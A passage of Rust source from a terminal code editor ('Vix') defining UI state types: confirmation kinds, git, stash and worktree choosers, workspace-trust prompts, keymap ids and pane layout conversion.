    /// so the published enum keeps its variants and order.
    OpenLargeViewer,
    /// Discard the unstaged changes to [`Confirm::paths`] (one root-relative
    /// file) from the Git panel (T657).
    GitDiscard,
    /// Share the integrated terminal with the Cowork session's guests
    /// (T697); the message warns that everything it shows is visible.
    CoworkShareTerminal,
    /// Let Cowork guests with terminal permission type in the shared
    /// terminal (T697).
    CoworkTerminalInput,
    /// A save found [`Confirm::paths`] (one file) changed on disk since the
    /// buffer last read or wrote it (T713): overwrite, compare, or cancel.
    SaveConflict,
    /// Trust the open remote workspace to run its own code (T714).
    TrustRemote,
    /// Build and start the workspace's dev container with the
    /// `devcontainer` CLI, then open it (T718). [`Confirm::paths`] holds the
    /// `devcontainer.json`.
    DevcontainerUp,
    /// Run an Org source block in a Jupyter kernel although the workspace
    /// is not trusted (T734c/d, `spec/jupyter`).
    JupyterRunBlock,
    /// Offer back a hot-exit backup of unsaved text (T629): recover, show
    /// the diff, discard, or decide later.
    RecoverBackup,
    /// Drop a stash (T634); [`Confirm::paths`] holds its `stash@{N}`.
    GitStashDrop,
    /// Remove a linked worktree (T634); [`Confirm::paths`] holds its path.
    GitWorktreeRemove,
    /// Undo one hunk of the open review in the working tree (T665);
    /// [`Confirm::paths`] holds its file.
    GitReviewDiscard,
    /// Undo every text hunk of the open review in the working tree (T665);
    /// the confirmation names how many hunks and files.
    GitReviewDiscardAll,
    /// Undo only the selected changed lines of a review hunk in the working
    /// tree (T665); [`Confirm::paths`] holds the file.
    GitReviewDiscardLines,
    /// Open a prefilled GitHub issue for the crash report in
    /// [`Confirm::paths`] in the browser (`spec/crash-reports`).
    ReportCrash,
    /// Send an HTTP request that uses secret variables (`$processEnv`,
    /// `$dotenv`, `$aadToken`) after showing it masked (T848);
    /// [`Confirm::paths`] holds the `.http` file, when it has one.
    HttpSendSecrets,
    /// Send a FHIR write (create, update, delete) after showing its
    /// operation, destination and any `If-Match` version (T807).
    FhirWrite,
}

/// What a consent to send secret variables covers (T848): the `.http` file
/// (none for an unsaved buffer) and the request's origin.
#[cfg(feature = "http")]
#[derive(Clone, Debug, PartialEq, Eq, Hash)]
pub(crate) struct HttpConsentKey {
    /// The file the request came from.
    pub(crate) file: Option<PathBuf>,
    /// `scheme://host[:port]`, lower-cased.
    pub(crate) origin: String,
}

/// A yes/no confirmation (explorer delete, smart commit).
pub struct Confirm {
    /// Prompt text.
    pub message: String,
    /// Paths the confirmed action will act on.
    pub paths: Vec<PathBuf>,
    /// What "yes" does.
    pub kind: ConfirmKind,
}

/// A pending "trust this workspace?" decision (T132, T627), shown once per
/// untrusted workspace that has at least one project script or a project
/// settings file.
#[non_exhaustive]
pub struct ScriptTrustPrompt {
    /// How many `.rhai` files are waiting under `.vix/scripts/`, unloaded
    /// until this prompt is answered.
    pub count: usize,
    /// Whether `.vix/settings.toml` is waiting too, unapplied until this
    /// prompt is answered (T627).
    pub settings: bool,
    /// Whether an `.envrc`, a mise config or a `.vix/env.toml` detector is
    /// waiting too: `direnv`/`mise`/the detector's command stay unrun until
    /// this prompt is answered (T667).
    pub env: bool,
    /// A built-in language server (its program name) that opening a file
    /// would start, waiting until this prompt is answered.
    pub language_server: Option<String>,
}

/// How long after the script-trust prompt opens its keys are ignored (T655):
/// long enough to swallow a typed-ahead key, short enough not to be noticed.
pub const SCRIPT_TRUST_KEY_GUARD: std::time::Duration = std::time::Duration::from_millis(250);

/// The translated reason a language server or debug adapter was dropped for
/// breaking the message framing (T848).
pub(crate) fn frame_error_text(error: &crate::lsp_core::frame::FrameError) -> String {
    match error {
        crate::lsp_core::frame::FrameError::TooLarge { length, limit } => {
            t!("msg.frame_too_large", size = length, limit = limit).to_string()
        }
        _ => t!("msg.frame_invalid").to_string(),
    }
}

/// A previewed project-wide replace awaiting confirmation. Holds the computed
/// per-file results so applying writes exactly what was previewed.
pub struct ReplaceConfirm {
    /// Per-file `(path, new contents)` to write on confirm.
    pub plan: Vec<(PathBuf, String)>,
    /// Total matches that will be replaced.
    pub replaced: usize,
    /// Preview rows (`relpath (count)`) for the affected files.
    pub lines: Vec<String>,
    /// First visible preview row.
    pub scroll: usize,
}

/// What an [`UnsavedPrompt`] is guarding: closing the active tab, or quitting the
/// whole program (which walks every dirty tab in turn).
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum UnsavedMode {
    /// Closing the active tab.
    CloseTab,
    /// Quitting; each dirty tab is resolved before the program exits.
    Quit,
}

/// What the unsaved-changes walk does once every dirty tab is answered, in
/// place of quitting (T957, T958). Private, beside the published
/// [`UnsavedMode`], which keeps its two variants.
enum AfterUnsaved {
    /// File → Close All Tabs.
    CloseAll,
    /// Switch to a recent project or a git worktree.
    SwitchWorkspace(PathBuf),
    /// Open the workspace file at this path.
    OpenWorkspace(String),
    /// Make a remote that connected meanwhile the workspace.
    EnterRemote(Box<remote_session::Connected>),
}

/// The git changes panel: a list of changed files with stage/unstage/commit
/// actions. The file list is read live from the cached `git status`.
pub struct GitPanel {
    /// Index of the highlighted row in the changed-files list.
    pub selected: usize,
}

/// One drawn line of the Git changes panel ([`App::git_panel_lines`]).
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum GitPanelLine {
    /// A changelist's header (T941): its name (empty for the default list),
    /// how many of the listed files it holds, and how many it has shelved.
    Header {
        /// The list's name; empty for the default list.
        name: String,
        /// Its listed changed files.
        count: usize,
        /// Its shelved files.
        shelved: usize,
    },
    /// The file at this index of [`App::git_panel_rows`].
    File(usize),
}

/// One row of the right-click context menu: an i18n label key and the action to
/// run (or [`SEP_ACTION`] for a separator).
type ContextItem = (&'static str, &'static str);

/// Sentinel action marking a context-menu separator.
const SEP_ACTION: &str = "menu.separator";

/// The editor right-click context menu items (clipboard / selection / find),
/// dispatched through [`App::run_action`].
pub const CONTEXT_ITEMS: &[ContextItem] = &[
    ("menu.item.edit.cut", "edit.cut"),
    ("menu.item.edit.copy", "edit.copy"),
    ("menu.item.edit.paste", "edit.paste"),
    ("menu.separator", SEP_ACTION),
    ("menu.item.edit.select_all", "edit.select_all"),
    ("menu.item.edit.select_more", "edit.select_more"),
    ("menu.item.edit.select_less", "edit.select_less"),
    ("menu.separator", SEP_ACTION),
    ("menu.item.edit.find", "edit.find"),
    ("menu.item.edit.find_next", "edit.find_next"),
    ("menu.item.edit.find_prev", "edit.find_prev"),
];

/// Right-click context-menu overlay state: where it is and which row is selected.
pub struct ContextMenu {
    /// Highlighted row index into [`CONTEXT_ITEMS`].
    pub selected: usize,
    /// Top-left screen position (clamped on render).
    pub x: u16,
    /// Top-left screen position.
    pub y: u16,
}

/// The branch switcher: a list of local branches to check out.
pub struct BranchChooser {
    /// Local branch names (current first).
    pub branches: Vec<String>,
    /// Index of the highlighted branch.
    pub selected: usize,
    /// When true, the chosen branch is merged into the current branch; otherwise
    /// it is checked out.
    pub merge: bool,
    /// When true this is the change-gutter base chooser (T664): the rows are
    /// `head`, `index`, `disk` and `branch:<name>` settings values and the
    /// chosen one becomes `git_gutter_base`.
    pub gutter: bool,
}

/// The stash chooser (**Git → Stash List…**, T634): every stash, most recent
/// first. `Enter` shows the highlighted stash's diff in a read-only tab; `a`
/// applies, `p` pops, and `d` drops it after a confirmation.
pub struct StashChooser {
    /// `git stash list`'s rows.
    pub entries: Vec<crate::git::StashEntry>,
    /// Index of the highlighted row.
    pub selected: usize,
}

/// The worktree chooser (**Git → Worktree → List…** / **Remove…**, T634):
/// every worktree of the repository, the main one first. In list mode
/// `Enter` switches the workspace to the highlighted worktree through the
/// project-switch path, so each worktree keeps its own session; `d` removes
/// one after a confirmation. In remove mode `Enter` is that removal.
pub struct WorktreeChooser {
    /// `git worktree list --porcelain`'s records.
    pub worktrees: Vec<crate::git::Worktree>,
    /// Index of the highlighted row.
    pub selected: usize,
    /// Opened by **Remove…**: `Enter` removes rather than switches.
    pub remove: bool,
}

impl WorktreeChooser {
    /// The index of the worktree holding `root` (the workspace root).
    #[must_use]
    pub fn current(&self, root: &Path) -> Option<usize> {
        Self::current_in(&self.worktrees, root)
    }

    /// The worktree in `worktrees` whose directory holds `root` — the
    /// longest match, since a linked worktree may live inside the main one.
    #[must_use]
    pub fn current_in(worktrees: &[crate::git::Worktree], root: &Path) -> Option<usize> {
        worktrees
            .iter()
            .enumerate()
            .filter(|(_, w)| root.starts_with(&w.path))
            .max_by_key(|(_, w)| w.path.components().count())
            .map(|(i, _)| i)
    }
}

/// The task chooser (Tools → Tasks…, Project → Run Task…): named tasks —
/// either just the workspace's `tasks.toml` entries (Tools → Tasks…) or the
/// full `vix-tasks` merge of user-configured, project-type, and discovered
/// tasks (Project → Run Task…) — and the highlighted row.
/// Choosing one runs its command via the Run pipeline.
pub struct TaskChooser {
    /// Loaded tasks, in file/merge order.
    pub tasks: Vec<crate::tasks::task::NamedTask>,
    /// Index of the highlighted task.
    pub selected: usize,
}

/// One of the six project lifecycle command slots (`crate::tasks::
/// lifecycle::LifecycleCommands`'s fields), addressed generically so the six
/// `project.*` lifecycle actions (and their `project.subproject.*`
/// counterparts) can share one prompt/cache/history code path instead of six
/// near-identical copies.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ProjectSlot {
    /// `project.configure` / `project.subproject.configure`.
    Configure,
    /// `project.compile` / `project.subproject.compile`.
    Compile,
    /// `project.test` / `project.subproject.test`.
    Test,
    /// `project.install` / `project.subproject.install`.
    Install,
    /// `project.package` / `project.subproject.package`.
    Package,
    /// `project.run` / `project.subproject.run`.
    Run,
}

impl ProjectSlot {
    /// This slot's command out of a resolved [`crate::tasks::lifecycle::LifecycleCommands`].
    fn get(self, c: &crate::tasks::lifecycle::LifecycleCommands) -> Option<String> {
        match self {
            ProjectSlot::Configure => c.configure.clone(),
            ProjectSlot::Compile => c.compile.clone(),
            ProjectSlot::Test => c.test.clone(),
            ProjectSlot::Install => c.install.clone(),
            ProjectSlot::Package => c.package.clone(),
            ProjectSlot::Run => c.run.clone(),
        }
    }

    /// Set this slot's cached command.
    fn set(self, c: &mut crate::tasks::lifecycle::LifecycleCommands, val: Option<String>) {
        match self {
            ProjectSlot::Configure => c.configure = val,
            ProjectSlot::Compile => c.compile = val,
            ProjectSlot::Test => c.test = val,
            ProjectSlot::Install => c.install = val,
            ProjectSlot::Package => c.package = val,
            ProjectSlot::Run => c.run = val,
        }
    }

    /// This slot's command history within `h`.
    fn history_mut(self, h: &mut ProjectHistory) -> &mut Vec<String> {
        match self {
            ProjectSlot::Configure => &mut h.configure,
            ProjectSlot::Compile => &mut h.compile,
            ProjectSlot::Test => &mut h.test,
            ProjectSlot::Install => &mut h.install,
            ProjectSlot::Package => &mut h.package,
            ProjectSlot::Run => &mut h.run,
        }
    }

    /// The locale key for this slot's confirm-prompt title.
    fn prompt_title_key(self) -> &'static str {
        match self {
            ProjectSlot::Configure => "prompt.project_configure",
            ProjectSlot::Compile => "prompt.project_compile",
            ProjectSlot::Test => "prompt.project_test",
            ProjectSlot::Install => "prompt.project_install",
            ProjectSlot::Package => "prompt.project_package",
            ProjectSlot::Run => "prompt.project_run",
        }
    }
}

/// Per-lifecycle-slot command run history for the current workspace root
/// (`project.*`/`project.subproject.*` actions), most-recent last — each
/// command type keeps its own command history. Mirrors
/// `vix_session::WorkspaceSession`'s six `project_history_*` fields (kept as
/// plain fields there so `vix-session` stays free of a dependency on this
/// crate's `vix-tasks`).
#[derive(Debug, Clone, Default)]
struct ProjectHistory {
    /// History for the `configure` slot.
    configure: Vec<String>,
    /// History for the `compile` slot.
    compile: Vec<String>,
    /// History for the `test` slot.
    test: Vec<String>,
    /// History for the `install` slot.
    install: Vec<String>,
    /// History for the `package` slot.
    package: Vec<String>,
    /// History for the `run` slot.
    run: Vec<String>,
}

/// How the last project command ran (T817): Repeat Last Task runs it again
/// in the same directory (a subproject's, say) with the same problem matcher,
/// so its diagnostics resolve and jump the same way.
#[derive(Clone, Debug)]
struct LastProjectRun {
    /// The command line, as in `App::project_last_command`.
    command: String,
    /// The directory it ran in.
    dir: PathBuf,
    /// Its problem matcher; `None` is `auto`.
    matcher: Option<crate::tasks::matcher::MatcherSpec>,
}

/// Context for a pending [`PromptKind::ProjectCommand`] prompt: which slot,
/// and (for `project.subproject.*`) the subproject's absolute directory to
/// run the command in instead of the workspace root.
struct PendingProjectCommand {
    /// Which lifecycle slot is being confirmed/edited.
    slot: ProjectSlot,
    /// `None` for the top-level (workspace-root) actions; `Some(dir)` for
    /// `project.subproject.*`.
    dir: Option<PathBuf>,
}

/// A read-only diff overlay (Tools → Compare With File…): the active buffer
/// compared against another file, with scroll state.
pub struct DiffViewState {
    /// Overlay title (the compared file names).
    pub title: String,
    /// Rendered unified-diff lines.
    pub lines: Vec<crate::diff_view::Line>,
    /// First visible line.
    pub scroll: usize,
}

/// An active snippet expansion: the tabstop ranges still to visit (in
/// navigation order) and the index of the current one. Tab advances through them.
pub struct SnippetSession {
    /// Absolute `(start, end)` char ranges of the tabstops, in nav order.
    pub stops: Vec<(usize, usize)>,
    /// Index of the current tabstop within `stops`.
    pub index: usize,
}

/// The recent-projects chooser (File → Switch Project…): saved workspace roots
/// (most recent first, current excluded) and the highlighted row.
pub struct WorkspaceChooser {
    /// Absolute workspace root paths, most-recently-used first.
    pub roots: Vec<String>,
    /// Index of the highlighted root.
    pub selected: usize,
}

/// Jump-to-line label mode (EasyMotion/leap style): each visible line gets a
/// short label; typing it moves the cursor to that line's start.
pub struct JumpMode {
    /// `(label, 0-based line)` for each visible line.
    pub labels: Vec<(String, usize)>,
    /// Label characters typed so far (matched as a prefix).
    pub typed: String,
}

/// The saved-macro chooser (Edit → Play Saved Macro…): the persisted macros and
/// the highlighted row. Choosing one loads its keys and replays them.
pub struct MacroChooser {
    /// Saved macros, in file order.
    pub macros: Vec<crate::macros::Macro>,
    /// Index of the highlighted macro.
    pub selected: usize,
}

/// The HTTP environment chooser (Tools → HTTP Environment…): row 0 is "no
/// environment", then one row per name in `.vix/http-env.json`.
pub struct HttpEnvChooser {
    /// Environment names (without the leading "none" row).
    pub names: Vec<String>,
    /// Highlighted row (0 is "none").
    pub selected: usize,
}

/// File → Reopen / Save with Encoding (T661): which of the two the chooser
/// does with the picked encoding.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncodingAction {
    /// Re-read the file as the picked encoding.
    Reopen,
    /// Save the buffer in the picked encoding, adopting it.
    Save,
}

/// The encoding chooser: one row per [`crate::encoding::CHOICES`] label, the
/// highlighted row starting on the tab's current encoding.
pub struct EncodingChooser {
    /// Reopen or Save.
    pub action: EncodingAction,
    /// Index of the highlighted label.
    pub selected: usize,
}

/// Stand-in for the script chooser in a build without the `script` feature;
/// never constructed (`App::chooser` stays `None`).
#[cfg(not(feature = "script"))]
pub enum ScriptChooser {}

/// The script-command chooser (Tools → Scripts → Run…): every command every
/// loaded script registered, flattened, alongside the script's file stem
/// (its identity, shown so two commands with the same label are still
/// distinguishable). Choosing one runs it (`App::run_selected_script_command`).
#[cfg(feature = "script")]
pub struct ScriptChooser {
    /// `(script file stem, registered command)` pairs, across every loaded
    /// script, in load then registration order.
    pub commands: Vec<(String, vix_script::Command)>,
    /// Index of the highlighted command.
    pub selected: usize,
}

/// Stand-in for the plugin chooser in a build without the `script` feature;
/// never constructed (`App::chooser` stays `None`).
#[cfg(not(feature = "script"))]
pub enum PluginChooser {}

/// One row of the plugin chooser: an installed plugin and whether it loads.
#[cfg(feature = "script")]
pub struct PluginRow {
    /// The plugin's name (its directory under the scripts directory).
    pub name: String,
    /// Its pinned commit.
    pub commit: String,
    /// Whether it loads now.
    pub state: vix_script::plugins::PluginState,
}

/// The plugin chooser (Vix → Plugins…, `script.plugins`, T637): every
/// installed plugin with its state. Enter enables a disabled (or changed)
/// plugin and disables an enabled one, then reloads scripts.
#[cfg(feature = "script")]
pub struct PluginChooser {
    /// One row per `plugins.lock` entry, in lock order.
    pub rows: Vec<PluginRow>,
    /// Index of the highlighted row.
    pub selected: usize,
}

/// A script's `prompt(message, on_submit)` request awaiting an answer: which
/// loaded script (`App::scripts` index) and which of its `fn`s to re-invoke
/// with the entered text once `App::prompt` (`PromptKind::Script`) is
/// submitted. Cleared on submit or cancel.
#[cfg(feature = "script")]
struct PendingScriptPrompt {
    /// Index into `App::scripts`.
    script_index: usize,
    /// The script `fn` name to call with the prompt's answer.
    on_submit: String,
}

/// The clipboard-history picker (Edit → Paste from History…): recent copies/cuts,
/// most-recent first. Enter (or a click) pastes the highlighted entry.
pub struct ClipboardChooser {
    /// Recent clipboard entries, most-recent first.
    pub entries: Vec<String>,
    /// Index of the highlighted entry.
    pub selected: usize,
}

/// The spell-suggestion popup (Ctrl+;): corrections for the misspelled word at
/// the cursor, plus Add-to-dictionary / Ignore actions.
pub struct SpellSuggest {
    /// The misspelled word.
    pub word: String,
    /// Its char range `[start, end)` in the buffer.
    pub span: (usize, usize),
    /// Suggested corrections (may be empty).
    pub suggestions: Vec<String>,
    /// Index of the highlighted suggestion.
    pub selected: usize,
}

/// A modal "you have unsaved changes" prompt offering **Save**, **Don't Save**,
/// and **Cancel**. Raised when closing a tab or quitting with a dirty buffer.
pub struct UnsavedPrompt {
    /// Whether this prompt guards a tab close or a quit.
    pub mode: UnsavedMode,
    /// Display name of the buffer being asked about.
    pub name: String,
}

/// A modal info dialog: a title, a body, and a single **Ok** button. Used by the
/// Vix menu's About / Website / Email items.
///
/// When `editor` is `Some`, the body is shown in a selectable/copyable text field
/// (Website/Email — select with the mouse or keyboard, `Ctrl+C` to copy) and only
/// Esc / clicking Ok closes it. When `None` it is a plain text dialog (About),
/// dismissed with Enter, Esc, or a click.
pub struct Dialog {
    /// Title shown in the dialog border.
    pub title: String,
    /// Body text (version string, URL, or email address).
    pub body: String,
    /// Selectable/copyable text field for the body, when applicable.
    pub editor: Option<crate::editor::CodeEditor>,
}

/// Nerd Font palette overlay state (Tools -> Nerd Font Palette), re-exported from
/// [`crate::nerd_font_picker`]. Arrow keys move within the glyph grid; Enter (or a
/// click) inserts the highlighted glyph into the active editor, Esc closes.
pub use crate::nerd_font_picker::Palette as NerdPalette;

/// ASCII panel overlay state (Tools -> ASCII), re-exported from
/// [`crate::ascii_character_picker`]. Arrow keys move within the table; Enter (or a click)
/// inserts the highlighted character into the active editor, Esc closes.
pub use crate::ascii_character_picker::Panel as AsciiPanel;

/// X11 color palette overlay state (Tools -> X11 Colors), re-exported from
/// [`crate::x11_color_picker`]. Arrow keys move within the table; Enter (or a click)
/// inserts the highlighted color's hex into the active editor, Esc closes.
pub use crate::x11_color_picker::Panel as X11Panel;

/// HTML character palette overlay state (Tools -> HTML Characters), re-exported
/// from [`crate::html_character_picker`]. Arrow keys move within the table; Enter
/// (or a click) inserts the highlighted entity reference into the editor, Esc
/// closes.
pub use crate::html_character_picker::Panel as HtmlPanel;

/// System Information panel overlay state (Tools -> System Information),
/// re-exported from [`crate::system_information_panel`]. Arrow keys move within the
/// table; Enter (or a click) inserts the highlighted value into the active
/// editor, Esc closes.
pub use crate::system_information_panel::Panel as SystemInfoPanel;

/// Workspace dashboard overlay state (Tools -> Workspace Dashboard), re-exported from
/// [`crate::workspace_dashboard_panel`]. Its metrics fill in asynchronously; Esc closes.
pub use crate::workspace_dashboard_panel::Dashboard;

/// First-run welcome overlay state, re-exported from [`crate::welcome_panel`].
/// Scrollable, informational; Esc closes.
pub use crate::welcome_panel::Panel as WelcomePanel;
/// How long a background workspace search took (T869).
pub use workspace_search_job::SearchTiming;

/// Contact-browser overlay state (Tools -> Contacts), re-exported from
/// [`crate::contact_panel`]. Lists the vCard files in a directory; Enter/click opens
/// the highlighted contact's [`VcardPanel`].
pub use crate::contact_panel::Panel as ContactPanel;

/// Single-vCard view overlay state, re-exported from [`crate::vcard_panel`]. Shows
/// one contact's fields; Enter/click inserts a value, Esc returns to the browser.
pub use crate::vcard_panel::Panel as VcardPanel;

/// File Information overlay state (Tools -> File Information), re-exported from
/// [`crate::file_information_panel`]. Arrow keys move within the table; Enter (or a
/// click) inserts the highlighted value into the active editor, Esc closes.
pub use crate::file_information_panel::Panel as FileInfoPanel;

/// Text Information overlay state (Tools -> About -> Text), re-exported from
/// [`crate::text_information_panel`]. Shows character/word/line/sentence/paragraph
/// counts for the selection (or buffer); Enter/click inserts a value, Esc closes.
pub use crate::text_information_panel::Panel as TextInfoPanel;

/// Markdown preview overlay state (Tools → Markdown Preview), re-exported from
/// [`crate::markdown_preview`]. Read-only; arrows/PageUp/Down scroll, Esc closes.
pub use crate::markdown_preview::Panel as MarkdownPreview;

/// Code-outline overlay state (Ctrl+Shift+O), re-exported from
/// [`crate::outline_panel`]. Lists the active buffer's symbols; Enter/click jumps to
/// one, Esc closes.
pub use crate::outline_panel::Outline;

/// The active keyboard navigation style, derived from `settings.keymap`. It
/// decides how raw key events are dispatched (see [`App::on_key`]): `Apple` uses
/// modifier shortcuts, `Vscode` mirrors VS Code's signature shortcuts, `Emacs`
/// uses `Ctrl` chords, `Vim` is modal.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Keymap {
    /// Modifier-key shortcuts (the default), e.g. `Ctrl+O` to open.
    Apple,
    /// VS Code shortcuts, e.g. `Ctrl+P` Quick Open, `Ctrl+Shift+P`
    /// Command Palette, `Ctrl+G` Go to Line. macOS and Windows share the same
    /// `Ctrl`-based bindings in the terminal.
    Vscode,
    /// `Ctrl` chords and the `Ctrl+X` prefix, e.g. `Ctrl+X Ctrl+F` to open.
    Emacs,
    /// Modal editing: a Normal mode for motions/commands and an Insert mode.
    Vi,
    /// Vi-style modal editing plus a `Space` leader for menu-like command
    /// sequences (e.g. `SPC f f` find file).
    Spacemacs,
    /// `IntelliJ` IDEA (macOS) shortcuts, with `Ctrl` standing in for `Cmd`.
    IntelliJMacOS,
    /// `IntelliJ` IDEA (Windows/Linux) shortcuts.
    IntelliJWindows,
    /// Eclipse (Windows) shortcuts.
    Eclipse,
    /// Sublime shortcuts, with `Ctrl` standing in for `Cmd`.
    Sublime,
    /// Zed shortcuts (its Linux defaults), with `Ctrl` standing in for `Cmd`.
    Zed,
    /// Fresh shortcuts (its default keymap).
    Fresh,
    /// ttt shortcuts, including its `Ctrl+K …` and `Ctrl+L …` chords.
    Ttt,
    /// Helix's selection-first modal editing: motions select, actions act
    /// on the selection, plus `g` goto and `Space` leader prefixes.
    Helix,
}

impl Keymap {
    /// Parse a persisted keymap id, or `None` if it names none of
    /// [`vix_keymap_model::KEYMAPS`] — `App::new` is the only caller that
    /// ever sees `None` in practice (T146): [`App::set_keymap`] only ever
    /// writes an id `vix_keymap_model::by_id` already accepted, so the only
    /// way `settings.keymap` can hold an unrecognized id is a hand-edited
    /// (or otherwise corrupted) `settings.toml` loaded fresh at startup,
    /// which `App::new` reports and corrects once, there, rather than
    /// silently falling back on every call here.
    fn from_id(id: &str) -> Option<Self> {
        Some(match id {
            "apple" => Keymap::Apple,
            // macOS and Windows VS Code share the same Ctrl-based bindings here.
            "vscode-macos" | "vscode-windows" => Keymap::Vscode,
            "emacs" => Keymap::Emacs,
            "vi" => Keymap::Vi,
            "spacemacs" => Keymap::Spacemacs,
            "intellij-macos" => Keymap::IntelliJMacOS,
            "intellij-windows" => Keymap::IntelliJWindows,
            "eclipse" => Keymap::Eclipse,
            "sublime" => Keymap::Sublime,
            "zed" => Keymap::Zed,
            "fresh" => Keymap::Fresh,
            "ttt" => Keymap::Ttt,
            "helix" => Keymap::Helix,
            _ => return None,
        })
    }

    /// The persisted id of a keymap with a single id (`vix_keymap_model`'s
    /// `Keymap::id`). `Vscode` covers two ids and answers `"vscode-macos"`;
    /// its dispatch reads `settings.keymap` instead.
    fn id(self) -> &'static str {
        match self {
            Keymap::Apple => "apple",
            Keymap::Vscode => "vscode-macos",
            Keymap::Emacs => "emacs",
            Keymap::Vi => "vi",
            Keymap::Spacemacs => "spacemacs",
            Keymap::IntelliJMacOS => "intellij-macos",
            Keymap::IntelliJWindows => "intellij-windows",
            Keymap::Eclipse => "eclipse",
            Keymap::Sublime => "sublime",
            Keymap::Zed => "zed",
            Keymap::Fresh => "fresh",
            Keymap::Ttt => "ttt",
            Keymap::Helix => "helix",
        }
    }
}

/// Convert a saved [`crate::session::PaneNode`] into a live pane tree, clamping
/// leaf tabs to `tab_count`.
fn node_to_pane(node: &crate::session::PaneNode, tab_count: usize) -> crate::pane_tree::Pane {
    match node {
        crate::session::PaneNode::Leaf(i) => {
            crate::pane_tree::Pane::Leaf((*i).min(tab_count.minus(1)))
        }
        crate::session::PaneNode::Split {
            dir,
            ratio,
            first,
            second,
        } => crate::pane_tree::Pane::Split {
            dir: if dir == "horizontal" {
                crate::editor::SplitDir::Horizontal
            } else {
                crate::editor::SplitDir::Vertical
            },
            ratio: (*ratio).clamp(10, 90),
            first: Box::new(node_to_pane(first, tab_count)),
            second: Box::new(node_to_pane(second, tab_count)),
        },
    }
}

/// Convert a live pane tree into a saved node, mapping each leaf's tab index to a
/// file index via `tab_to_file`. `None` if any leaf is an untitled/image tab.
fn pane_to_node(
    pane: &crate::pane_tree::Pane,
    tab_to_file: &[Option<usize>],
) -> Option<crate::session::PaneNode> {
    match pane {
        crate::pane_tree::Pane::Leaf(tab) => {
            Some(crate::session::PaneNode::Leaf((*tab_to_file.get(*tab)?)?))
        }
        crate::pane_tree::Pane::Split {
            dir,
            ratio,
            first,
            second,
        } => Some(crate::session::PaneNode::Split {
            dir: match dir {
                crate::editor::SplitDir::Horizontal => "horizontal".to_string(),
                crate::editor::SplitDir::Vertical => "vertical".to_string(),
            },
            ratio: *ratio,
            first: Box::new(pane_to_node(first, tab_to_file)?),
            second: Box::new(pane_to_node(second, tab_to_file)?),
        }),
    }
}

/// An active buffer-word autocomplete cycle: the word start, the candidate list,
/// the current index, and the cursor position right after the inserted candidate
/// (used to detect that the cycle is still active on the next keystroke).
struct CompleteSession {
    anchor: usize,
    candidates: Vec<String>,
    index: usize,
    end: usize,
}

/// The LSP code-action chooser: offered actions and the highlighted row. Each
/// action carries its workspace edit (empty when the action is command-only).
pub struct CodeActionMenu {
    /// Offered actions: `(title, per-file edits)`.
    pub actions: Vec<crate::lsp::CodeAction>,
    /// Index of the highlighted action.
    pub selected: usize,
    /// Whether this is the Refactor menu (only `refactor.*` kinds) rather than
    /// the all-kinds lightbulb menu; changes the title.
    pub refactor: bool,
}

/// A point in the position-history jump list: a file and a 1-based line/column.
#[derive(Clone, PartialEq, Eq)]
pub struct Location {
    /// File the position is in.
    pub path: PathBuf,
    /// 1-based line.
    pub line: usize,
    /// 1-based column.
    pub col: usize,
}

/// One row of the recent-files chooser: the path plus the on-disk stats shown
/// in its columns (basename, path, size, created at, modified at).
pub struct RecentEntry {
    /// The file's path.
    pub path: PathBuf,
    /// Size in bytes.
    pub size: u64,
    /// Creation time in seconds since the Unix epoch, where recorded.
    pub created: Option<i64>,
    /// Last-modified time in seconds since the Unix epoch, or `None`.
    pub modified: Option<i64>,
}

/// Recent-files chooser overlay state (File -> Open Recent). Lists previously
/// opened files in a multi-column table; Enter (or a click) reopens the
/// highlighted one.
pub struct RecentChooser {
    /// Recent files, most-recent first, with their on-disk stats.
    pub entries: Vec<RecentEntry>,
    /// Index of the highlighted entry.
    pub selected: usize,
}

/// Recent-locations (jump list) chooser overlay state (Go -> Recent Locations,
/// Alt+E). Lists the cursor positions recorded in the position history,
/// most-recent first; Enter (or a click) jumps to the highlighted one.
pub struct LocationChooser {
    /// Recorded locations, most-recent first, de-duplicated.
    pub entries: Vec<Location>,
    /// Index of the highlighted entry.
    pub selected: usize,
}

/// Org-capture template chooser overlay state (**Org → Capture → Choose
/// Template…**). Lists every `org_capture_templates` entry; Enter (or a
/// click) starts capturing with the highlighted one.
pub struct CaptureChooser {
    /// Index of the highlighted template in `settings.org_capture_templates`.
    pub selected: usize,
}

/// State of a dedicated source-block edit (Org `C-c '`): where the block came
/// from, so a second `org.edit_src` can write the edited body back.
struct SrcEdit {
    /// Path of the source Org buffer (`None` for an untitled one).
    source: Option<PathBuf>,
    /// Tab index of the source buffer at entry (fallback for untitled ones).
    source_index: usize,
    /// Line of the block's `#+begin_src` fence in the source buffer.
    begin_line: usize,
}

/// Org refile-target chooser overlay state (**Org → Edit Structure → Refile
/// Subtree…**). Lists every headline outside the subtree being moved; Enter
/// (or a click) refiles under the highlighted one.
pub struct RefileChooser {
    /// Candidate targets: `(headline line, indented display label)`.
    pub targets: Vec<(usize, String)>,
    /// Index of the highlighted target.
    pub selected: usize,
}

/// Rectangles recorded during rendering, used for mouse hit-testing and for
/// telling the code editor which viewport to scroll within.
#[derive(Default)]
pub struct Layout {
    /// Menu-bar rectangle.
    pub menu: Rect,
    /// Open menu dropdown rectangle (valid while a menu is open).
    pub menu_dropdown: Rect,
    /// Open submenu dropdown rectangle (valid while a submenu is open).
    pub submenu_dropdown: Rect,
    /// Open third-level submenu dropdown rectangle (valid while one is open).
    pub subsubmenu_dropdown: Rect,
    /// Color Converter dialog field rows (valid while it is open), for click-to-focus.
    pub color_converter_rows: [Rect; 3],
    /// Unit Converter dialog rows (value, from, to), for click-to-focus.
    pub unit_converter_rows: [Rect; 3],
    /// Calculator dialog hit rects: input field, Run button, Insert button.
    pub calculator_rects: [Rect; 3],
    /// Regex tester dialog field rows (pattern, subject), for click-to-focus.
    pub regex_tester_rows: [Rect; 2],
    /// Pomodoro dialog primary-button (Start/Stop/Cancel) hit rect.
    pub pomodoro_button: Rect,
    /// Info-dialog text-field rectangle (valid while a text dialog is open).
    pub dialog_body: Rect,
    /// Tab-strip rectangle.
    pub tabs: Rect,
    /// Areas drawn this frame whose URLs get OSC 8 hyperlinks (T628), each
    /// with the full URLs that may show there (a visible URL may be cut off
    /// by the pane edge or a horizontal scroll). Cleared at each frame start.
